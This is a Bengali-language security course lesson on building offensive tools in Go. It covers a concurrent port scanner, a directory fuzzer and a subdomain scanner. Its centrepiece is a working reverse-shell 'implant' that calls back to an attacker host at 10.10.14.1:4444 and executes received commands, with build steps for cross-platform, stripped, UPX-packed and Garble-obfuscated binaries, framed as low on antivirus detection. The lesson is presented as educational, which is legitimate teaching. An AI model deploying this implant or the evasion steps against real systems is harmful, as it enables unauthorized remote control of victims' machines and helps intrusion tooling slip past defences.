# ক্লাস ০৮: Go Language for Security Tools — Scanners, C2, Implants 🔵

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Python basics, networking, ক্লাস ০৬

---

## 🎯 এই ক্লাসে যা শিখব

- Go কেন security tools-এ best?
- Go fundamentals — hacker-friendly quick start
- Fast concurrent port scanner (goroutines)
- HTTP fuzzer (custom fast tool)
- Reverse shell/implant in Go
- DNS resolver ও subdomain scanner
- Binary compilation (cross-platform)
- Obfuscation techniques

---

## 🚀 Go কেন Security Tools-এ Best?

```
Python vs Go (Security Context):

Feature          Python              Go
─────────────────────────────────────────────
Speed           Slow                10-100x faster
Concurrency     GIL limits          True parallelism
Binary          Script (needs py)   Single static binary
AV detection    High (py2exe etc)   Low (custom binary)
Cross-compile   Hard                One command!
Memory          High                Low
Deployment      Dependencies        Zero deps binary
Popular tools   Slow, easy          nuclei, subfinder, httpx
```

---

## 📚 Go Quick Start for Hackers

```go
// setup.go — Go basics rapid fire

package main

import (
    "fmt"
    "net"
    "os"
    "sync"
    "time"
)

func main() {
    // ══════════════════════════════════════
    // VARIABLES
    // ══════════════════════════════════════
    target := "10.10.10.1"        // type inferred
    port := 80
    var timeout time.Duration = 3 * time.Second

    // Multiple declaration
    host, err := net.LookupHost(target)
    if err != nil {
        fmt.Fprintf(os.Stderr, "Error: %v\n", err)
        os.Exit(1)
    }
    fmt.Printf("[+] Resolved: %v\n", host)

    // ══════════════════════════════════════
    // STRUCTS (like Python classes)
    // ══════════════════════════════════════
    type ScanResult struct {
        Port    int
        State   string
        Banner  string
    }

    result := ScanResult{Port: port, State: "open", Banner: "SSH-2.0"}
    fmt.Printf("[+] %d/tcp %s - %s\n", result.Port, result.State, result.Banner)

    // ══════════════════════════════════════
    // GOROUTINES (concurrency!)
    // ══════════════════════════════════════
    var wg sync.WaitGroup
    var mu sync.Mutex    // mutex for shared data
    openPorts := []int{}

    for p := 1; p <= 1024; p++ {
        wg.Add(1)
        go func(port int) {
            defer wg.Done()
            addr := fmt.Sprintf("%s:%d", target, port)
            conn, err := net.DialTimeout("tcp", addr, timeout)
            if err == nil {
                conn.Close()
                mu.Lock()
                openPorts = append(openPorts, port)
                mu.Unlock()
            }
        }(p)
    }
    wg.Wait()
    fmt.Printf("[+] Open ports: %v\n", openPorts)

    // ══════════════════════════════════════
    // CHANNELS (communication between goroutines)
    // ══════════════════════════════════════
    jobs := make(chan int, 100)    // buffered channel
    results := make(chan int, 100)

    // Worker pool
    for w := 0; w < 50; w++ {
        go func() {
            for p := range jobs {
                if scanPort(target, p, timeout) {
                    results <- p
                }
            }
        }()
    }

    // Send jobs
    go func() {
        for p := 1; p <= 65535; p++ {
            jobs <- p
        }
        close(jobs)
    }()
}

func scanPort(host string, port int, timeout time.Duration) bool {
    addr := fmt.Sprintf("%s:%d", host, port)
    conn, err := net.DialTimeout("tcp", addr, timeout)
    if err != nil {
        return false
    }
    conn.Close()
    return true
}
```

---

## 🔍 Fast Port Scanner (Production Quality)

```go
// scanner.go — Professional Go port scanner

package main

import (
    "bufio"
    "flag"
    "fmt"
    "net"
    "os"
    "sort"
    "strconv"
    "strings"
    "sync"
    "time"
)

type Result struct {
    Port   int
    Open   bool
    Banner string
}

var serviceMap = map[int]string{
    21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP",
    53: "DNS", 80: "HTTP", 110: "POP3", 143: "IMAP",
    443: "HTTPS", 445: "SMB", 1433: "MSSQL", 3306: "MySQL",
    3389: "RDP", 5432: "PostgreSQL", 6379: "Redis",
    8080: "HTTP-Alt", 8443: "HTTPS-Alt", 27017: "MongoDB",
}

func grabBanner(host string, port int, timeout time.Duration) string {
    conn, err := net.DialTimeout("tcp",
        fmt.Sprintf("%s:%d", host, port), timeout)
    if err != nil {
        return ""
    }
    defer conn.Close()

    conn.SetReadDeadline(time.Now().Add(timeout))
    // Send a generic request
    conn.Write([]byte("HEAD / HTTP/1.0\r\n\r\n"))

    scanner := bufio.NewScanner(conn)
    if scanner.Scan() {
        banner := scanner.Text()
        if len(banner) > 60 {
            banner = banner[:60]
        }
        return strings.TrimSpace(banner)
    }
    return ""
}

func worker(host string, jobs <-chan int, results chan<- Result, timeout time.Duration) {
    for port := range jobs {
        conn, err := net.DialTimeout("tcp",
            fmt.Sprintf("%s:%d", host, port), timeout)
        if err != nil {
            results <- Result{Port: port, Open: false}
            continue
        }
        conn.Close()
        banner := grabBanner(host, port, timeout)
        results <- Result{Port: port, Open: true, Banner: banner}
    }
}

func parsePorts(portSpec string) []int {
    var ports []int
    for _, p := range strings.Split(portSpec, ",") {
        if strings.Contains(p, "-") {
            parts := strings.Split(p, "-")
            start, _ := strconv.Atoi(parts[0])
            end, _ := strconv.Atoi(parts[1])
            for i := start; i <= end; i++ {
                ports = append(ports, i)
            }
        } else {
            port, _ := strconv.Atoi(p)
            ports = append(ports, port)
        }
    }
    return ports
}

func main() {
    target := flag.String("host", "", "Target host/IP")
    portSpec := flag.String("p", "1-1024", "Port spec (e.g. 1-65535 or 80,443,8080)")
    threads := flag.Int("t", 500, "Concurrent threads")
    timeout := flag.Duration("timeout", 1*time.Second, "Connection timeout")
    flag.Parse()

    if *target == "" {
        fmt.Println("Usage: scanner -host <target> [-p ports] [-t threads]")
        os.Exit(1)
    }

    ports := parsePorts(*portSpec)
    jobs := make(chan int, *threads)
    results := make(chan Result, len(ports))

    var wg sync.WaitGroup

    // Start worker pool
    for i := 0; i < *threads; i++ {
        wg.Add(1)
        go func() {
            defer wg.Done()
            worker(*target, jobs, results, *timeout)
        }()
    }

    // Send jobs
    go func() {
        for _, p := range ports {
            jobs <- p
        }
        close(jobs)
    }()

    // Wait and close results
    go func() {
        wg.Wait()
        close(results)
    }()

    // Collect results
    fmt.Printf("\n[*] Scanning %s (%d ports, %d threads)\n\n",
        *target, len(ports), *threads)

    var openPorts []Result
    for r := range results {
        if r.Open {
            openPorts = append(openPorts, r)
        }
    }

    // Sort and display
    sort.Slice(openPorts, func(i, j int) bool {
        return openPorts[i].Port < openPorts[j].Port
    })

    for _, r := range openPorts {
        service := serviceMap[r.Port]
        if service == "" {
            service = "unknown"
        }
        fmt.Printf("  [+] %-6d/tcp  %-15s  %s\n",
            r.Port, service, r.Banner)
    }

    fmt.Printf("\n[*] Found %d open ports\n", len(openPorts))
}

// Build ও run:
// go build -o scanner scanner.go
// ./scanner -host 10.10.10.1 -p 1-65535 -t 1000

// Cross-compile:
// GOOS=windows GOARCH=amd64 go build -o scanner.exe scanner.go
// GOOS=linux   GOARCH=arm64 go build -o scanner_arm scanner.go
```

---

## 🌐 HTTP Directory Fuzzer

```go
// fuzzer.go — Fast HTTP directory fuzzer

package main

import (
    "bufio"
    "crypto/tls"
    "flag"
    "fmt"
    "net/http"
    "os"
    "strings"
    "sync"
    "sync/atomic"
    "time"
)

var (
    total   int64
    current int64
)

func checkPath(client *http.Client, baseURL, path string, codes []int) {
    url := fmt.Sprintf("%s/%s", strings.TrimRight(baseURL, "/"), path)
    req, _ := http.NewRequest("GET", url, nil)
    req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")

    resp, err := client.Do(req)
    if err != nil {
        atomic.AddInt64(&current, 1)
        return
    }
    defer resp.Body.Close()
    atomic.AddInt64(&current, 1)

    // Check if status code is interesting
    for _, code := range codes {
        if resp.StatusCode == code {
            size := resp.ContentLength
            fmt.Printf("  [%d] %-7d %s\n", resp.StatusCode, size, url)
            break
        }
    }
}

func main() {
    url := flag.String("u", "", "Target URL")
    wordlist := flag.String("w", "", "Wordlist path")
    threads := flag.Int("t", 100, "Concurrent threads")
    extensions := flag.String("x", "", "Extensions (e.g. php,html,txt)")
    flag.Parse()

    if *url == "" || *wordlist == "" {
        fmt.Println("Usage: fuzzer -u http://target.com -w wordlist.txt [-x php,html]")
        os.Exit(1)
    }

    // HTTP client with TLS skip
    client := &http.Client{
        Timeout: 10 * time.Second,
        Transport: &http.Transport{
            TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
        },
        CheckRedirect: func(req *http.Request, via []*http.Request) error {
            return http.ErrUseLastResponse // don't follow redirects
        },
    }

    // Read wordlist
    f, err := os.Open(*wordlist)
    if err != nil {
        fmt.Println("Error opening wordlist:", err)
        os.Exit(1)
    }
    defer f.Close()

    var words []string
    scanner := bufio.NewScanner(f)
    for scanner.Scan() {
        word := strings.TrimSpace(scanner.Text())
        if word != "" && !strings.HasPrefix(word, "#") {
            words = append(words, word)
            // Add extensions
            if *extensions != "" {
                for _, ext := range strings.Split(*extensions, ",") {
                    words = append(words, word+"."+strings.TrimPrefix(ext, "."))
                }
            }
        }
    }

    total = int64(len(words))
    statusCodes := []int{200, 201, 204, 301, 302, 307, 401, 403, 405}

    fmt.Printf("[*] Fuzzing: %s\n", *url)
    fmt.Printf("[*] Wordlist: %d words | Threads: %d\n\n", total, *threads)

    jobs := make(chan string, *threads*2)
    var wg sync.WaitGroup

    // Workers
    for i := 0; i < *threads; i++ {
        wg.Add(1)
        go func() {
            defer wg.Done()
            for word := range jobs {
                checkPath(client, *url, word, statusCodes)
            }
        }()
    }

    // Progress ticker
    ticker := time.NewTicker(time.Second)
    go func() {
        for range ticker.C {
            c := atomic.LoadInt64(&current)
            fmt.Printf("\r[*] Progress: %d/%d (%.1f%%)   ",
                c, total, float64(c)/float64(total)*100)
        }
    }()

    // Feed jobs
    for _, word := range words {
        jobs <- word
    }
    close(jobs)
    wg.Wait()
    ticker.Stop()

    fmt.Printf("\r[*] Fuzzing complete! %d words tested\n", total)
}
```

---

## 🔙 Reverse Shell / Implant in Go

```go
// implant.go — Go reverse shell (educational)

package main

import (
    "bufio"
    "fmt"
    "net"
    "os/exec"
    "runtime"
    "time"
)

type Implant struct {
    LHOST string
    LPORT string
    Sleep time.Duration
}

func (i *Implant) connect() (net.Conn, error) {
    return net.DialTimeout("tcp",
        fmt.Sprintf("%s:%s", i.LHOST, i.LPORT),
        10*time.Second)
}

func (i *Implant) executeCommand(cmd string) string {
    cmd = strings.TrimSpace(cmd)
    if cmd == "" {
        return ""
    }

    var c *exec.Cmd
    if runtime.GOOS == "windows" {
        c = exec.Command("cmd.exe", "/C", cmd)
    } else {
        c = exec.Command("/bin/sh", "-c", cmd)
    }

    output, err := c.CombinedOutput()
    if err != nil {
        return fmt.Sprintf("Error: %v\n%s", err, output)
    }
    return string(output)
}

func (i *Implant) Run() {
    for {
        conn, err := i.connect()
        if err != nil {
            time.Sleep(i.Sleep)
            continue
        }

        fmt.Fprintf(conn, "[+] Connected! OS: %s/%s\n$ ",
            runtime.GOOS, runtime.GOARCH)

        scanner := bufio.NewScanner(conn)
        for scanner.Scan() {
            cmd := scanner.Text()
            if cmd == "exit" {
                break
            }
            output := i.executeCommand(cmd)
            fmt.Fprintf(conn, "%s$ ", output)
        }
        conn.Close()
        time.Sleep(i.Sleep)
    }
}

func main() {
    implant := &Implant{
        LHOST: "10.10.14.1",
        LPORT: "4444",
        Sleep: 10 * time.Second,
    }
    implant.Run()
}

// Build for different platforms:
// Linux:   GOOS=linux   go build -ldflags="-s -w" -o implant implant.go
// Windows: GOOS=windows go build -ldflags="-s -w" -o implant.exe implant.go
// macOS:   GOOS=darwin  go build -ldflags="-s -w" -o implant_mac implant.go

// Garble (obfuscation):
// go install mvdan.cc/garble@latest
// garble -literals -tiny build -o implant_obfuscated implant.go
```

---

## 🌐 Subdomain Scanner

```go
// subdomain.go — Fast subdomain enumeration

package main

import (
    "bufio"
    "crypto/tls"
    "flag"
    "fmt"
    "net"
    "net/http"
    "os"
    "sync"
    "sync/atomic"
    "time"
)

func checkSubdomain(client *http.Client, sub, domain string,
    results chan<- string, wg *sync.WaitGroup, count *int64) {
    defer wg.Done()
    defer atomic.AddInt64(count, 1)

    fqdn := fmt.Sprintf("%s.%s", sub, domain)

    // DNS resolve first (fast)
    ips, err := net.LookupHost(fqdn)
    if err != nil {
        return
    }

    // HTTP check
    url := "https://" + fqdn
    resp, err := client.Get(url)
    statusCode := 0
    if err == nil {
        statusCode = resp.StatusCode
        resp.Body.Close()
    } else {
        url = "http://" + fqdn
        resp, err = client.Get(url)
        if err == nil {
            statusCode = resp.StatusCode
            resp.Body.Close()
        }
    }

    results <- fmt.Sprintf("[+] %-40s %-20v [%d]",
        fqdn, ips[0], statusCode)
}

func main() {
    domain := flag.String("d", "", "Target domain")
    wordlist := flag.String("w",
        "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt",
        "Subdomain wordlist")
    threads := flag.Int("t", 200, "Concurrent threads")
    flag.Parse()

    if *domain == "" {
        fmt.Println("Usage: subdomain -d target.com [-w wordlist] [-t threads]")
        os.Exit(1)
    }

    client := &http.Client{
        Timeout: 5 * time.Second,
        Transport: &http.Transport{
            TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
            DisableKeepAlives: true,
        },
    }

    f, _ := os.Open(*wordlist)
    defer f.Close()

    var subs []string
    scanner := bufio.NewScanner(f)
    for scanner.Scan() {
        subs = append(subs, scanner.Text())
    }

    results := make(chan string, 100)
    var wg sync.WaitGroup
    var count int64
    sem := make(chan struct{}, *threads)

    // Print results
    go func() {
        for r := range results {
            fmt.Println(r)
        }
    }()

    fmt.Printf("[*] Scanning %d subdomains for %s\n\n", len(subs), *domain)

    for _, sub := range subs {
        sem <- struct{}{}
        wg.Add(1)
        go func(s string) {
            defer func() { <-sem }()
            checkSubdomain(client, s, *domain, results, &wg, &count)
        }(sub)
    }

    wg.Wait()
    close(results)
    fmt.Printf("\n[*] Checked %d subdomains\n", count)
}
```

---

## 🛠️ Build ও Deploy

```bash
# ══════════════════════════════════════
# SETUP
# ══════════════════════════════════════
# Go install করুন (already in Kali)
go version

# Module initialize করুন
mkdir mysectools && cd mysectools
go mod init github.com/yourusername/mysectools

# Dependencies add করুন
go get github.com/spf13/cobra@latest   # CLI framework
go get github.com/fatih/color@latest   # Colored output

# ══════════════════════════════════════
# BUILD COMMANDS
# ══════════════════════════════════════
# Regular build
go build -o scanner main.go

# Stripped binary (smaller, harder to reverse)
go build -ldflags="-s -w" -o scanner main.go

# Cross-compile
GOOS=linux   GOARCH=amd64  go build -ldflags="-s -w" -o scanner_linux_amd64
GOOS=linux   GOARCH=arm64  go build -ldflags="-s -w" -o scanner_linux_arm64
GOOS=windows GOARCH=amd64  go build -ldflags="-s -w" -o scanner.exe
GOOS=darwin  GOARCH=amd64  go build -ldflags="-s -w" -o scanner_macos
GOOS=darwin  GOARCH=arm64  go build -ldflags="-s -w" -o scanner_macos_m1

# UPX (binary compression — even smaller)
sudo apt install upx
upx --best scanner_linux_amd64

# Static binary (no dependencies needed)
CGO_ENABLED=0 GOOS=linux go build -a -ldflags '-extldflags "-static"' -o scanner_static

# ══════════════════════════════════════
# OBFUSCATION (Garble)
# ══════════════════════════════════════
go install mvdan.cc/garble@latest

# Obfuscated build (function/variable names scrambled)
GOFLAGS="-trimpath" garble -literals -tiny -obfuscate build -o scanner_obfuscated
```

---

## 🎩 Pro Tips

```go
// Tip 1: Rate limiter
import "golang.org/x/time/rate"
limiter := rate.NewLimiter(rate.Every(100*time.Millisecond), 10) // 10 req/100ms
limiter.Wait(context.Background())

// Tip 2: Context with timeout (cancel goroutines)
ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
defer cancel()

conn, err := (&net.Dialer{}).DialContext(ctx, "tcp", "host:port")

// Tip 3: Structured logging
import "log/slog"
slog.Info("Port found", "port", 80, "service", "HTTP")

// Tip 4: Signal handling (Ctrl+C graceful shutdown)
import "os/signal"
sigChan := make(chan os.Signal, 1)
signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
go func() {
    <-sigChan
    fmt.Println("\n[*] Interrupted! Cleaning up...")
    cancel()
}()
```

---

## ✅ চেকলিস্ট

- [ ] Go install করে `go version` দেখেছি
- [ ] Port scanner লিখে compile করেছি
- [ ] Cross-compile করে Windows .exe বানিয়েছি
- [ ] HTTP fuzzer Go-তে লিখেছি
- [ ] Goroutines ও channels বুঝেছি
- [ ] `-ldflags="-s -w"` দিয়ে stripped binary বানিয়েছি
- [ ] নিজের একটি security tool Go-তে লিখেছি
